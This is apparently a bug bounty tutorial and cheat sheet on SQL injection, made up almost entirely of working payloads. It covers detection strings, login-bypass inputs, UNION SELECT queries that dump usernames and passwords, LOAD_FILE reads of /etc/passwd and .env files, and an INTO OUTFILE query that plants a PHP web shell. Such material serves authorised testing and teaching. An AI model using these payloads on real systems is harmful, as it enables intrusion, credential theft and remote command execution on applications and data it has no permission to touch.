# SQL Injection Vulnerabilities

## Introduction to SQL Injection Vulnerabilities

SQL injection in the bug bounty context is about finding injections in real applications — not just textbook examples. Modern apps use ORMs and prepared statements for most queries, but there are always edge cases: search functions, sorting/ordering parameters, filter fields, reporting endpoints, and legacy code.

### Where to look in real apps

```
Search bars                      → WHERE name LIKE '%INPUT%'
Sort/order parameters            → ORDER BY INPUT
Filter dropdowns                 → WHERE category = 'INPUT'
ID parameters in REST APIs       → WHERE id = INPUT
Date range filters               → WHERE date BETWEEN 'START' AND 'END'
Login forms                      → WHERE username = 'INPUT' AND password = 'INPUT'
Password reset by email          → WHERE email = 'INPUT'
```

### Quick test

Add a single quote to any parameter:

```
?id=1'
?search=test'
?sort=name'
```

Look for:
- SQL error messages in the response
- Page behavior change (empty page vs normal)
- Different content returned

---

## Discovering SQL Injections

### Manual detection

```sql
-- Basic error test
?id=1'
?id=1"
?id=1`

-- Boolean tests
?id=1 AND 1=1    -- should return normal
?id=1 AND 1=2    -- should return empty/different

-- Time-based detection (when no visual difference)
?id=1; SELECT SLEEP(5)--
?id=1' AND SLEEP(5)--
?id=1 AND (SELECT * FROM (SELECT(SLEEP(5)))a)--
```

### Error messages to look for

```
You have an error in your SQL syntax near '...'
Warning: mysql_fetch_array()
ORA-01756: quoted string not properly terminated
Microsoft OLE DB Provider for SQL Server error
```

Even a generic 500 error when adding `'` is a signal worth investigating further.

---

## Bypassing Admin Login Using Logical Operators

Classic SQL injection login bypass:

```sql
-- Vulnerable query
SELECT * FROM users WHERE username = 'INPUT' AND password = 'INPUT'

-- Payload in username field
admin'--
-- Result: SELECT * FROM users WHERE username = 'admin'--' AND ...
-- The -- comments out the password check

-- OR-based bypass
' OR '1'='1
' OR 1=1--
' OR 'a'='a'--
admin' OR '1'='1
```

### More bypass variants

```sql
' OR 1-- -
') OR ('1'='1
')) OR (('1'='1
admin'/*
' OR 1=1#          -- MySQL uses # for comments
```

---

## Selecting Data From the Database

After confirming injection, use UNION SELECT to extract data:

```sql
-- Find column count
?id=1 ORDER BY 1--    -- works
?id=1 ORDER BY 2--    -- works
?id=1 ORDER BY 3--    -- error → 2 columns

-- Find reflected positions
?id=1 UNION SELECT 1,2--
-- Whichever number appears in the response is the reflected column

-- Extract database info
?id=1 UNION SELECT database(),2--
?id=1 UNION SELECT user(),2--
?id=1 UNION SELECT version(),2--

-- List all tables
?id=1 UNION SELECT table_name,2 FROM information_schema.tables WHERE table_schema=database()--

-- List columns in a table
?id=1 UNION SELECT column_name,2 FROM information_schema.columns WHERE table_name='users'--
```

---

## Accessing The Database Admin Records

```sql
-- Extract usernames and passwords from users table
?id=1 UNION SELECT username,password FROM users--

-- Combine multiple columns
?id=1 UNION SELECT concat(username,':',password),2 FROM users--

-- Dump all users at once
?id=1 UNION SELECT group_concat(username,':',password SEPARATOR '\n'),2 FROM users--

-- Check if current DB user has admin privileges
?id=1 UNION SELECT grantee,privilege_type FROM information_schema.user_privileges--
```

### Reading files (if FILE privilege granted)

```sql
?id=1 UNION SELECT LOAD_FILE('/etc/passwd'),2--
?id=1 UNION SELECT LOAD_FILE('/var/www/html/.env'),2--
```

### Writing web shell

```sql
?id=1 UNION SELECT '<?php system($_GET["cmd"]); ?>',2
  INTO OUTFILE '/var/www/html/shell.php'--
```

---

_@kayShahbaaz (kayn0x)_
